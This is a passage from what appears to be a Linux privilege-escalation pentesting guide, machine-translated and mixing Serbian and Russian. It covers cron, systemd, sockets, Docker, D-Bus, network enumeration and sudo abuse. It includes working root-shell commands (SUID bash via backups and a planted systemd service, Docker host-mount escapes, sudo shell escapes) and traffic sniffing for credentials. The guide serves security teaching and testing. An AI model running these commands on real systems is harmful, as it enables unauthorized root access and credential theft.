Uspešna zamena potpisana je procurenim privatnim materijalom za potpisivanje pomoću ELF potpisivača. Njegova [dokumentacija o formatu](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) opisuje odeljak potpisa izveden iz izvršne datoteke `.text`. Nije pokazano da samo dodavanje sertifikata ili odgovarajućeg niza u `.text_sig` zadovoljava nevidljivu proveru. Pre nego što zaključite da je binarna datoteka sa potpisom koja može da se menja iskoristiva, proverite stvarnu zakazanu putanju, efektivna prava upisa, root poziv i pravila provere. Odeljak `.text_sig` sam po sebi samo je naznaka za proveru.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Često pokretani cron zadaci

Možete da nadgledate procese kako biste pronašli one koji se izvršavaju svakih 1, 2 ili 5 minuta. Možda možete to da iskoristite za eskalaciju privilegija.

Na primer, da biste **nadgledali na svakih 0,1 s tokom 1 minuta**, **sortirali po broju izvršavanja komandi u rastućem redosledu** i obrisali komande koje su izvršene najviše puta, možete da uradite sledeće:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Možete da koristite i** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (nadgledaće i izlistati svaki proces koji se pokrene).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Резервне копије са привилегијама root које чувају битове режима које је поставио нападач (pg_basebackup)

Ако cron посао у власништву root-а покреће `pg_basebackup` (или било коју рекурзивну копију) над директоријумом базе података у који можете да уписујете, можете подметнути **SUID/SGID бинарну датотеку** која ће бити поново копирана као **root:root** , са истим битовима режима, у одредиште резервне копије.<sup>[[26]](#references)</sup>

Уобичајени ток откривања (као корисник базе података са ниским привилегијама):
- Користите `pspy` да уочите cron посао root-а који сваког минута позива нешто попут `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/`.
- Проверите да ли можете да уписујете у изворни кластер (нпр. `/var/lib/postgresql/14/main`) и да ли одредиште (`/opt/backups/current`) након покретања посла постаје у власништву root-а.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Ово функционише зато што `pg_basebackup` приликом копирања кластера чува битове режима датотека; када га покрене root, одредишне датотеке наслеђују **власништво root-а + SUID/SGID битове које је изабрао нападач**. Сваки сличан привилеговани поступак прављења резервне копије или копирања који чува дозволе и уписује на локацију са које је могуће извршавање подложан је нападу.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Невидљиви cron послови

Могуће је направити cron посао тако што се **после коментара дода знак за повратак на почетак реда** (без знака за нови ред), а cron посао ће радити. Пример (обратите пажњу на знак за повратак на почетак реда):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Да бисте открили овакве скривене уносе, прегледајте cron датотеке алатима који приказују контролне знакове:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Servisi

### <span class="translation-source-anchor" id="writable-service-files"></span>Датотеке _.service_ у које се може уписивати

Проверите да ли можете да уписујете у неку датотеку `.service`. Ако можете, **можете да је измените** тако да **извршава** ваша **задња врата када се услуга** **покрене**, **поново покрене** или **заустави** (можда ћете морати да сачекате да се машина поново покрене).\
На пример, направите задња врата унутар датотеке .service помоћу **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Бинарне датотеке услуга у које се може уписивати

Имајте на уму да, ако имате **дозволу за упис у бинарне датотеке које извршавају услуге**, можете да их замените задњим вратима, па ће се она извршити када се услуге поново покрену.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd PATH — релативне путање

PATH који користи **systemd** можете да видите помоћу:

```bash
systemctl show-environment
```

Ако утврдите да можете да **уписујете** у неки од директоријума у путањи, можда ћете моћи да **повисите привилегије**. Потражите **релативне путање које се користе у конфигурационим датотекама услуга** , као што су:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Затим направите **извршну датотеку** са **истим именом као бинарна датотека из релативне путање** у директоријуму systemd PATH у који можете да уписујете. Када се од услуге затражи да изврши рањиву радњу (**покретање**, **заустављање**, **поновно учитавање**), извршиће се ваша **задња врата** (корисници без привилегија обично не могу да покрећу и заустављају услуге, али проверите да ли можете да користите `sudo -l`).

**Сазнајте више о услугама помоћу `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Тајмери**

**Тајмери** су датотеке јединица systemd-а чији се назив завршава са `**.timer**` и које управљају датотекама `**.service**` или догађајима. **Тајмери** се могу користити као алтернатива cron-у, јер имају уграђену подршку за календарске и монотоне временске догађаје и могу да се извршавају асинхроно.

Sve tajmere možete izlistati pomoću:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Tajmeri sa dozvolom za upis

Ako možete da izmenite tajmer, možete podesiti da izvršava neki od postojećih objekata systemd.unit (kao što su `.service` ili `.target`)

```bash
Unit=backdoor.service
```

U dokumentaciji možete pročitati šta je jedinica:

> Jedinica koja se aktivira kada ovaj tajmer istekne. Argument je naziv jedinice čiji nastavak nije „.timer“. Ako nije navedena, podrazumevana vrednost je servis koji ima isti naziv kao jedinica tajmera, ali bez nastavka. (Pogledajte iznad.) Preporučuje se da naziv aktivirane jedinice i naziv jedinice tajmera budu isti, osim nastavka.

Dakle, da biste zloupotrebili ovu dozvolu, potrebno je da:

- Pronađete neku systemd jedinicu (kao što je `.service`) koja **izvršava binarnu datoteku u koju se može upisivati**
- Pronađete neku systemd jedinicu koja **izvršava relativnu putanju** i imate **dozvolu za upis** u **systemd putanju** (da biste se lažno predstavili kao ta izvršna datoteka)

**Saznajte više o tajmerima pomoću komande `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Omogućavanje tajmera**

Da biste omogućili tajmer, potrebne su vam root privilegije i treba da izvršite:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Imajte na umu da se **tajmer** **aktivira** stvaranjem simboličke veze do njega na `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## <span class="translation-source-anchor" id="sockets"></span>Soketi

Unix domenski soketi (UDS) omogućavaju **komunikaciju između procesa** na istoj ili različitim mašinama u okviru modela klijent–server. Za komunikaciju između računara koriste standardne Unix datoteke deskriptora, a podešavaju se pomoću datoteka `.socket`.<sup>[[14]](#references)</sup>

Soketi se mogu konfigurisati pomoću datoteka `.socket`.

**Saznajte više o soketima pomoću komande `man systemd.socket`.** U ovoj datoteci može se konfigurisati nekoliko zanimljivih parametara:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Ove opcije se razlikuju, ali su objedinjene kako bi **označile gde će soket osluškivati** (putanja do datoteke AF_UNIX soketa, adresa IPv4/6 i/ili broj porta na kojem će osluškivati itd.)
- `Accept`: Prima logičku vrednost. Ako je **true**, za svaku dolaznu vezu pokreće se **instanca servisa** i prosleđuje joj se samo soket veze. Ako je **false**, svi soketi koji osluškuju **prosleđuju se pokrenutoj servisnoj jedinici**, a za sve veze pokreće se samo jedna servisna jedinica. Ova vrednost se zanemaruje kod datagramskih soketa i FIFO redova, gde jedna servisna jedinica bezuslovno obrađuje sav dolazni saobraćaj. **Podrazumevana vrednost je false**. Iz razloga performansi, preporučuje se da nove demone pišete tako da podržavaju `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: Prihvata jedan ili više komandnih redova koji se **izvršavaju pre** , odnosno **nakon** što se **soketi**/FIFO-ovi za osluškivanje **kreiraju** i povezuju, tim redosledom. Prvi token komandnog reda mora biti apsolutna putanja do datoteke, iza koje slede argumenti za proces.
- `ExecStopPre`, `ExecStopPost`: Додатне **команде** које се **извршавају пре** или **након** слушајућих **сокета**/FIFO датотека, која се **затварају** и уклањају, редом.
- `Service`: Наводи назив **сервисне** јединице **коју треба активирати** при **долазном саобраћају**. Ово подешавање је дозвољено само за сокете са Accept=no. Подразумевано се користи сервис истог назива као сокет (уз замену суфикса). У већини случајева не би требало да буде потребно користити ову опцију.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Датотеке .socket са дозволом за писање

Ако пронађете **уписиву** датотеку `.socket`, на почетак одељка `[Socket]` можете да **додате** нешто попут: `ExecStartPre=/home/kali/sys/backdoor`, па ће се бацкдор извршити пре креирања сокета. Зато ћете **вероватно морати да сачекате да се машина поново покрене.**\
_Имајте на уму да систем мора да користи конфигурацију те датотеке сокета, иначе се бацкдор неће извршити_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Активирање сокета + путања јединице са дозволом за писање (креирање недостајућег сервиса)

Још једна погрешна конфигурација са великим утицајем је:

- јединица сокета са `Accept=no` и `Service=<name>.service`
- недостаје референцирана сервисна јединица
- нападач може да уписује у `/etc/systemd/system` (или неку другу путању за претрагу јединица)

У том случају, нападач може да креира `<name>.service`, а затим да изазове саобраћај ка сокету како би systemd учитао и извршио нови сервис као root.

Кратак ток:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Сокети са дозволом за писање

Ако **откријете сокет у који можете да уписујете** (_овде говоримо о Unix сокетима, а не о конфигурационим `.socket` датотекама_), онда **можете да комуницирате** са тим сокетом и можда искористите неку рањивост.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Набрајање Unix сокета

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Сирова веза

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Пример експлоатације:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP сокети

Имајте на уму да можда постоје **сокети који ослушкују HTTP** захтеве (_не говорим о .socket датотекама, већ о датотекама које служе као Unix сокети_). То можете да проверите помоћу:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Ако сокет **одговори на HTTP** захтев, онда можете да **комуницирате** са њим и можда **искористите неку рањивост**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Docker сокет са дозволом за писање

Docker сокет, који се често налази на `/var/run/docker.sock`, критична је датотека коју треба заштитити. Podrazumevano, dozvoljeno je pisanje korisniku `root` i članovima grupe `docker`. Pristup ovoj utičnici sa dozvolom za pisanje može dovesti do eskalacije privilegija. Evo pregleda kako se to može izvesti i alternativnih metoda ako Docker CLI nije dostupan.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Eskalacija privilegija pomoću Docker CLI-ja**

Ako imate pristup Docker utičnici sa dozvolom za pisanje, privilegije možete eskalirati pomoću sledećih komandi:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Ove komande omogućavaju pokretanje kontejnera sa root pristupom sistemu datoteka hosta.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Direktno korišćenje Docker API-ja**

Ako Docker CLI nije dostupan, Docker utičnica se i dalje može zloupotrebiti pomoću sirovog HTTP-a preko Unix utičnice. Najpouzdaniji postupak je:

- napravite pomoćni kontejner koji dugo radi, sa root direktorijumom hosta montiranim kao bind mount
- pokrenite ga
- napravite `exec` instancu unutar tog pomoćnog kontejnera
- pokrenite `exec` instancu i pročitajte izlaz preko API-ja

**Izlistajte Docker slike**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Napravite i pokrenite pomoćni kontejner**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Napravite exec instancu**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Pokrenite exec instancu i pročitajte izlaz**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Ovaj pristup je obično pouzdaniji od pokušaja ručnog upravljanja komandom `attach` pomoću `socat` ili `nc -U`. Kada možete da napravite pomoćni kontejner sa `/:/host`, možete da koristite dodatne `exec` instance za čitanje datoteka kao što je `/host/root/...`, dodavanje SSH ključeva u `/host/root/.ssh` ili izmenu datoteka za pokretanje hosta.

### <span class="translation-source-anchor" id="others"></span>Остало

Imajte na umu da, ako imate dozvole za pisanje u Docker utičnicu zato što ste **član grupe `docker`** , imate [**više načina za eskalaciju privilegija**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Ako [**Docker API osluškuje na portu** , možda ćete moći i da ga kompromitujete](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Pogledajte **druge načine za izlazak iz kontejnera ili zloupotrebu okruženja za izvršavanje kontejnera radi eskalacije privilegija** u odeljcima:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Eskalacija privilegija pomoću Containerd-a (ctr)

Ako utvrdite da možete da koristite komandu **`ctr`** , pročitajte sledeću stranicu jer **možda možete da je zloupotrebite za eskalaciju privilegija**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Eskalacija privilegija pomoću **RunC**

Ako možete da koristite komandu **`runc`** , pročitajte sledeću stranicu jer **možda možete da je zloupotrebite za eskalaciju privilegija**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus je sofisticirani **sistem za međuprocesnu komunikaciju (IPC)** koji aplikacijama omogućava efikasnu interakciju i razmenu podataka. Osmišljen imajući u vidu savremene Linux sisteme, pruža robustan okvir za različite oblike komunikacije među aplikacijama.<sup>[[16]](#references)</sup>

Sistem je prilagodljiv i podržava osnovni IPC koji unapređuje razmenu podataka između procesa, po uzoru na **unapređene UNIX domenske sokete**. Osim toga, omogućava emitovanje događaja ili signala, čime podstiče neometanu integraciju sistemskih komponenti. Na primer, signal Bluetooth demona o dolaznom pozivu može da podstakne muzički plejer da utiša zvuk, čime se poboljšava korisničko iskustvo. Pored toga, D-Bus podržava sistem udaljenih objekata, što pojednostavljuje zahteve za uslugama i pozive metoda između aplikacija i olakšava procese koji su tradicionalno bili složeni.

D-Bus funkcioniše po **modelu dozvola i zabrana** i upravlja dozvolama za poruke (pozivi metoda, emitovanje signala itd.) na osnovu ukupnog dejstva pravila koja se podudaraju. Ove smernice određuju interakcije sa magistralom i mogu omogućiti eskalaciju privilegija iskorišćavanjem tih dozvola.

Primer takve smernice u datoteci `/etc/dbus-1/system.d/wpa_supplicant.conf` prikazuje dozvole koje korisniku root omogućavaju da bude vlasnik usluge `fi.w1.wpa_supplicant1`, kao i da joj šalje poruke i prima ih od nje.

Smernice bez navedenog korisnika ili grupe primenjuju se univerzalno, dok se smernice u „podrazumevanom“ kontekstu primenjuju na sve slučajeve koji nisu obuhvaćeni drugim posebnim smernicama.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Ovde naučite kako da popišete i iskoristite D-Bus komunikaciju:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Mreža**

Uvek je zanimljivo popisati mrežu i utvrditi položaj mašine.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Opšte popisivanje

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Ako aktivna stavka `/etc/inetd.conf` pokreće GNU Inetutils `telnetd` kao root, proverite konfigurisanu verziju binarne datoteke i lokalni port koji osluškuje, čak i kada je port vezan samo za loopback. GNU Inetutils verzije od 1.9.3 do 2.7 sadržale su [zaobilaženje Telnet autentifikacije](https://seclists.org/oss-sec/2026/q1/89), pri čemu je vrednost `USER` koju je dostavio klijent prosleđivana komandi `login -f` (CVE-2026-24061). Proces ili niz verzije predstavljaju indikaciju; pre nego što zaključite da je sistem izložen, proverite da li je dobavljač primenio zakrpu i utvrdite koji je demon zaista pokrenut. Više detalja potražite u [vodiču za Telnet](../../../network-services-pentesting/pentesting-telnet.md).

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Brza početna procena odlaznog filtriranja

Ako host može da izvršava komande, ali povratne veze ne uspevaju, brzo proverite filtriranje DNS-a, transportnog saobraćaja, proksija i ruta:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Otvoreni portovi

Uvek proverite mrežne usluge pokrenute na mašini sa kojima ranije niste mogli da stupite u interakciju:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Klasifikujte portove koji osluškuju prema adresi vezivanja:

- `0.0.0.0` / `[::]`: dostupno na svim lokalnim mrežnim interfejsima.
- `127.0.0.1` / `::1`: доступно только локально (подходит для туннелирования/проброса).
- Конкретные внутренние IP-адреса (например, `10.x`, `172.16/12`, `192.168.x`, `fe80::`): обычно доступны только из внутренних сегментов.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Порядок проверки сервисов, доступных только локально

После компрометации хоста сервисы, привязанные к `127.0.0.1`, часто впервые становятся доступны из вашей оболочки. Быстрый порядок действий:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS в качестве сетевого сканера (только сетевой режим)

Помимо локальных проверок на повышение привилегий, linPEAS может работать как специализированный сетевой сканер. Он использует доступные в `$PATH` двоичные файлы (обычно `fping`, `ping`, `nc`, `ncat`) и не устанавливает инструменты.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Если указать `-d`, `-p` или `-i` без `-t`, linPEAS работает исключительно как сетевой сканер (пропуская остальные проверки на повышение привилегий).

### <span class="translation-source-anchor" id="sniffing"></span>Перехват трафика

Проверьте, можете ли вы перехватывать трафик. Если можете, возможно, удастся получить учётные данные.

```
timeout 1 tcpdump
```

Краткие практические проверки:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Интерфейс обратной петли (`lo`) особенно ценен после эксплуатации, поскольку многие сервисы, доступные только изнутри, передают там токены, файлы cookie и учётные данные:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Сначала захватите трафик, разберите его позже:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Корисници

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Общее перечисление

Проверьте, **кто** вы, какие у вас **привилегии** , какие **пользователи** есть в системе, кто из них может **войти в систему** и у кого есть **привилегии root:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>Большой UID

В некоторых версиях Linux была ошибка, позволявшая пользователям с **UID > INT_MAX** повышать привилегии. Подробнее: [здесь](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [здесь](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) и [здесь](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Используйте уязвимость** с помощью команды: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Группы

Проверьте, не **состоите ли вы в какой-либо группе** , которая может дать вам привилегии root:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Буфер обмена

Проверьте, нет ли в буфере обмена чего-нибудь интересного (если это возможно)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Политика лозинки

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Poznate lozinke

Ako **znate neku lozinku** u okruženju, **pokušajte da se prijavite kao svaki korisnik** koristeći tu lozinku.

### <span class="translation-source-anchor" id="su-brute"></span>Su brute-force

Ako vam ne smeta da pravite mnogo buke, a na računaru postoje binarni fajlovi `su` i `timeout`, možete pokušati da brute-force napadom otkrijete lozinku korisnika pomoću alata [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
Alat [**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) sa parametrom `-a` takođe pokušava da brute-force napadom otkrije lozinke korisnika.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Zloupotreba upisivog PATH-a

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Ako utvrdite da možete **da upisujete u neku fasciklu u okviru promenljive $PATH** , možda ćete moći da eskalirate privilegije tako što ćete **napraviti backdoor u fascikli u koju možete da upisujete** , pod imenom neke komande koja će biti izvršena od strane drugog korisnika (idealno root) i koja se **ne učitava iz fascikle koja se u promenljivoj $PATH nalazi pre** vaše fascikle u koju možete da upisujete.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO i SUID

Možda vam je dozvoljeno da izvršavate određene komande pomoću sudo-a ili one mogu imati SUID bit. Proverite pomoću:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Neke **neočekivane komande omogućavaju čitanje i/ili upisivanje u datoteke, pa čak i izvršavanje komande**.<sup>[[8]](#references)</sup> Na primer:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Sudo konfiguracija može korisniku da omogući izvršavanje određene komande sa privilegijama drugog korisnika, bez poznavanja lozinke.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

U ovom primeru korisnik `demo` može da pokrene `vim` kao `root`; sada je lako dobiti shell dodavanjem SSH ključa u root direktorijum ili pozivanjem komande `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>Nepod navodnicima navedeno poređenje u Bash skripti pokrenutoj pomoću sudo-a

U Bash-u je desna strana izraza `[[ "$protected" == $candidate ]]` obrazac. Ako sudo skripta sa root privilegijama popunjava `candidate` iz datoteke koju kontroliše pozivalac, vrednost kao što je `prefix*` može da se poklopi sa početkom zaštićenog niza. Različite putanje za uspeh i grešku mogu zatim da otkriju prefiks. Stavite desnu stranu pod navodnike (`[[ "$protected" == "$candidate" ]]`) kada je potrebno doslovno poređenje. Pre nego što nepoređenje pod navodnicima proglasite iskoristivim, proverite stvarne sudo argumente, poreklo ulaznih podataka i ponašanje grana koje se može uočiti. Priručnik za [GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) definiše ovo ponašanje obrazaca.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Datoteke projekata PrusaSlicer-a pokrenute pomoću sudo-a

Neograničeno sudo ovlašćenje sa mogućnošću pokretanja kao root za `prusaslicer` ili `prusa-slicer` treba preispitati ako pozivalac može da bira `.3mf` projekat koji se obrađuje. Projekat može da sadrži skriptu za naknadnu obradu koja se pokreće pri izvozu G-koda; posebno pripremljeni projekti mogu da izvrše komande u programu PrusaSlicer do verzije 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Pre nego što zaključite da je moguće doseći granicu privilegija, proverite efektivno sudo pravilo, verziju binarne datoteke i zakrpe dobavljača, izvor projekta i da li se relevantni put za izvoz zaista pokreće. Fiksni argument projekta ili efektivna politika `NOEXEC` mogu da promene ishod. Sama činjenica da je program za sečenje instaliran ne dokazuje postojanje puta za eskalaciju privilegija.

### SETENV

Ova direktiva omogućava korisniku da **postavi promenljivu okruženja** dok izvršava nešto:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
